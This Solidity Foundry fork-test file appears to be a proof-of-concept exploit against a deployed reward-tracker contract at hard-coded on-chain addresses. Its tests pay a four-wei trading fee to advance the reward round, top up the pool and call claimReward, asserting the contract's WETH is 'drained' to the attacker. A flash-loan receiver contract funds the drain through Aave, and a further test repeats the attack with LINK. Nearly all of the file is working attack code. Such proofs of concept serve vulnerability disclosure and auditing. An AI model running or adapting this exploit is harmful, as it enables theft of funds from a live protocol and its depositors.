// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface IRewardTracker {
    struct RewardInfo { address[] tokenList; uint256[] rewardAmountList; uint256[] nextRewardAmountList; }
    function payTradingFee(address token, uint256 paidFee) external;
    function updateRewardInfo() external;
    function claimReward() external;
    function currentInfoIndex() external view returns (uint256);
    function lastCalculateTime() external view returns (uint256);
    function queryRewardInfo(uint256) external view returns (RewardInfo memory);
    function userLastClaimIndexMap(address) external view returns (uint256);
    function allowedTokenList(uint256) external view returns (address);
    function bonusRate() external view returns (uint256);
    function offset() external view returns (uint256);
    function calculateInterval() external view returns (uint256);
}

interface IPool {
    function flashLoanSimple(address receiverAddress, address asset, uint256 amount, bytes calldata params, uint16 referralCode) external;
    function FLASHLOAN_PREMIUM_TOTAL() external view returns (uint128);
}

contract AaveReceiver {
    IRewardTracker constant RT = IRewardTracker(0x8d6Fd7e2806D6FEb1B18394705b7CC28DcdB51f0);
    IERC20 constant WETH = IERC20(0x82aF49447D8a07e3bd95BD0d56f35241523fBab1);
    uint256 public profit;
    uint256 public premiumPaid;
    uint256 public borrowed;
    uint256 public topupUsed;

    function executeOperation(address asset, uint256 amount, uint256 premium, address, bytes calldata) external returns (bool) {
        require(asset == address(WETH));
        uint256 idx = RT.currentInfoIndex();
        IRewardTracker.RewardInfo memory ri = RT.queryRewardInfo(idx);
        uint256 poolWeth;
        for (uint i; i < ri.tokenList.length; i++) if (ri.tokenList[i] == address(WETH)) poolWeth = ri.rewardAmountList[i];
        WETH.approve(address(RT), type(uint256).max);
        RT.payTradingFee(address(WETH), 4);
        uint256 rtAfterFee = WETH.balanceOf(address(RT));
        uint256 topup = poolWeth - rtAfterFee;
        WETH.transfer(address(RT), topup);
        RT.claimReward();
        premiumPaid = premium;
        borrowed = amount;
        topupUsed = topup;
        uint256 owed = amount + premium;
        WETH.approve(msg.sender, owed);
        profit = WETH.balanceOf(address(this)) - owed;
        return true;
    }
}

contract LiquiXForkTest is Test {
    IRewardTracker constant RT = IRewardTracker(0x8d6Fd7e2806D6FEb1B18394705b7CC28DcdB51f0);
    IERC20 constant WETH = IERC20(0x82aF49447D8a07e3bd95BD0d56f35241523fBab1);
    IPool constant AAVE = IPool(0x794a61358D6845594F94dc1DB02A252b5b4814aD);
    address constant STALE = 0x8d6Fd7e2806D6FEb1B18394705b7CC28DcdB51f0;
    address constant AAVE_ATOKEN_WETH = 0xe50fA9b3c56FfB159cB0FCA61F5c9D750e8128c8;
    address constant BALANCER_VAULT = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;

    function _poolWeth(uint256 idx) internal view returns (uint256 poolWeth) {
        IRewardTracker.RewardInfo memory ri = RT.queryRewardInfo(idx);
        for (uint i; i < ri.tokenList.length; i++) if (ri.tokenList[i] == address(WETH)) poolWeth = ri.rewardAmountList[i];
    }

    function test_state_at_pin() public {
        emit log_named_uint("block.number", block.number);
        emit log_named_uint("block.timestamp", block.timestamp);
        emit log_named_uint("currentInfoIndex", RT.currentInfoIndex());
        emit log_named_uint("lastCalculateTime", RT.lastCalculateTime());
        emit log_named_uint("calculateInterval", RT.calculateInterval());
        emit log_named_uint("bonusRate", RT.bonusRate());
        emit log_named_uint("offset", RT.offset());
        emit log_named_uint("RT WETH balance", WETH.balanceOf(address(RT)));
        emit log_named_uint("Aave aToken WETH liquidity", WETH.balanceOf(AAVE_ATOKEN_WETH));
        emit log_named_uint("Balancer Vault WETH balance", WETH.balanceOf(BALANCER_VAULT));
        emit log_named_uint("Aave flashloan premium bps", AAVE.FLASHLOAN_PREMIUM_TOTAL());
    }

    function test_fresh_exploit_all_tokens() public {
        uint256 idx = RT.currentInfoIndex();
        require(block.timestamp - RT.lastCalculateTime() >= RT.calculateInterval(), "not stale");
        uint256 poolWeth = _poolWeth(idx);
        uint256 rtWethBefore = WETH.balanceOf(address(RT));
        emit log_named_uint("block.number", block.number);
        emit log_named_uint("block.timestamp", block.timestamp);
        emit log_named_uint("round", idx);
        emit log_named_uint("poolWeth", poolWeth);
        emit log_named_uint("rtWethBefore", rtWethBefore);
        assertGt(poolWeth, rtWethBefore);

        IRewardTracker.RewardInfo memory ri = RT.queryRewardInfo(idx);
        uint256 n = ri.tokenList.length;
        address[] memory toks = new address[](n);
        uint256[] memory aBal = new uint256[](n);
        uint256[] memory rBalBefore = new uint256[](n);
        for (uint i; i < n; i++) {
            toks[i] = ri.tokenList[i];
            aBal[i] = IERC20(toks[i]).balanceOf(address(0xA77ACB));
            rBalBefore[i] = IERC20(toks[i]).balanceOf(address(RT));
            emit log_named_address("token", toks[i]);
            emit log_named_uint("  poolAmt", ri.rewardAmountList[i]);
            emit log_named_uint("  rtBalBefore", rBalBefore[i]);
        }

        address attacker = address(0xA77ACB);
        vm.deal(attacker, 1 ether);
        vm.startPrank(attacker);
        WETH.deposit{value: 0.23 ether}();
        uint256 attackerStart = WETH.balanceOf(attacker);
        WETH.approve(address(RT), type(uint256).max);
        RT.payTradingFee(address(WETH), 4);
        assertEq(RT.currentInfoIndex(), idx + 1, "round advanced");
        uint256 rtBalAfterFee = WETH.balanceOf(address(RT));
        uint256 topup = poolWeth - rtBalAfterFee;
        emit log_named_uint("rtBalAfterFee", rtBalAfterFee);
        emit log_named_uint("topup", topup);
        WETH.transfer(address(RT), topup);
        RT.claimReward();
        uint256 attackerEnd = WETH.balanceOf(attacker);
        vm.stopPrank();

        emit log_named_int("WETH net profit (wei)", int256(attackerEnd) - int256(attackerStart));
        assertEq(attackerEnd - attackerStart, rtWethBefore, "profit equals pre-existing RT WETH balance");
        assertEq(WETH.balanceOf(address(RT)), 0, "RT WETH drained");
        for (uint i; i < n; i++) {
            uint256 afterBal = IERC20(toks[i]).balanceOf(attacker);
            uint256 rAfter = IERC20(toks[i]).balanceOf(address(RT));
            emit log_named_address("after token", toks[i]);
            emit log_named_int("  attacker delta", int256(afterBal) - int256(aBal[i]));
            emit log_named_int("  RT delta", int256(rAfter) - int256(rBalBefore[i]));
        }
        emit log_named_uint("userLastClaimIndex", RT.userLastClaimIndexMap(attacker));
    }

    function test_fresh_exploit_control_no_topup_reverts() public {
        uint256 idx = RT.currentInfoIndex();
        uint256 poolWeth = _poolWeth(idx);
        uint256 rtWethBefore = WETH.balanceOf(address(RT));
        assertGt(poolWeth, rtWethBefore);
        address attacker = address(0xA77ACC);
        vm.deal(attacker, 1 ether);
        vm.startPrank(attacker);
        WETH.deposit{value: 0.001 ether}();
        WETH.approve(address(RT), type(uint256).max);
        RT.payTradingFee(address(WETH), 4);
        vm.expectRevert();
        RT.claimReward();
        vm.stopPrank();
        emit log_named_uint("control_no_topup_reverted", 1);
    }

    function test_fresh_control_fresh_claim_no_fee() public {
        address attacker = address(0xA77ACD);
        vm.startPrank(attacker);
        vm.deal(attacker, 1 ether);
        vm.expectRevert();
        RT.claimReward();
        vm.stopPrank();
        emit log_named_uint("control_no_fee_claim_reverted", 1);
    }

    function test_fresh_exploit_aave_flashloan() public {
        uint256 idx = RT.currentInfoIndex();
        uint256 poolWeth = _poolWeth(idx);
        uint256 rtWethBefore = WETH.balanceOf(address(RT));
        uint256 topup = poolWeth - (rtWethBefore + 4);
        uint256 borrowAmt = topup + 4;
        emit log_named_uint("block.number", block.number);
        emit log_named_uint("borrowAmt", borrowAmt);
        emit log_named_uint("topup", topup);
        emit log_named_uint("rtWethBefore", rtWethBefore);
        emit log_named_uint("Aave aToken WETH liquidity", WETH.balanceOf(AAVE_ATOKEN_WETH));
        assertGt(WETH.balanceOf(AAVE_ATOKEN_WETH), borrowAmt, "Aave liquidity");
        AaveReceiver recv = new AaveReceiver();
        AAVE.flashLoanSimple(address(recv), address(WETH), borrowAmt, "0x", 0);
        uint256 expectedFee = (borrowAmt * uint256(AAVE.FLASHLOAN_PREMIUM_TOTAL()) + 9999) / 10000;
        assertEq(recv.premiumPaid(), expectedFee, "premium = 5 bps");
        assertEq(recv.profit(), rtWethBefore - expectedFee, "net profit = RT balance - flashloan fee");
        emit log_named_uint("flashloan borrowed", recv.borrowed());
        emit log_named_uint("flashloan topup", recv.topupUsed());
        emit log_named_uint("flashloan premiumPaid", recv.premiumPaid());
        emit log_named_uint("aave_receiver_profit", recv.profit());
        emit log_named_uint("expectedFee", expectedFee);
    }

    function test_fresh_exploit_link_choice() public {
        uint256 idx = RT.currentInfoIndex();
        address LINK = 0xf97f4df75117a78c1A5a0DBb814Af92458539FB4;
        IRewardTracker.RewardInfo memory ri = RT.queryRewardInfo(idx);
        uint256 poolLink;
        uint256 nextLink;
        for (uint i; i < ri.tokenList.length; i++) if (ri.tokenList[i] == LINK) { poolLink = ri.rewardAmountList[i]; nextLink = ri.nextRewardAmountList[i]; }
        uint256 rtLinkBefore = IERC20(LINK).balanceOf(address(RT));
        emit log_named_uint("LINK poolLink", poolLink);
        emit log_named_uint("LINK rtLinkBefore", rtLinkBefore);
        address attacker = address(0xA77ACE);
        deal(LINK, attacker, 1 ether);
        vm.startPrank(attacker);
        uint256 start = IERC20(LINK).balanceOf(attacker);
        IERC20(LINK).approve(address(RT), type(uint256).max);
        RT.payTradingFee(LINK, 4);
        if (IERC20(LINK).balanceOf(address(RT)) < poolLink) {
            IERC20(LINK).transfer(address(RT), poolLink - IERC20(LINK).balanceOf(address(RT)));
        }
        RT.claimReward();
        uint256 end = IERC20(LINK).balanceOf(attacker);
        vm.stopPrank();
        emit log_named_int("LINK net profit (wei)", int256(end) - int256(start));
        if (rtLinkBefore >= poolLink) {
            assertEq(end - start, poolLink - 4, "LINK profit = pool - fee when solvent");
        } else {
            assertEq(end - start, rtLinkBefore, "LINK profit = RT balance when short");
        }
    }
}
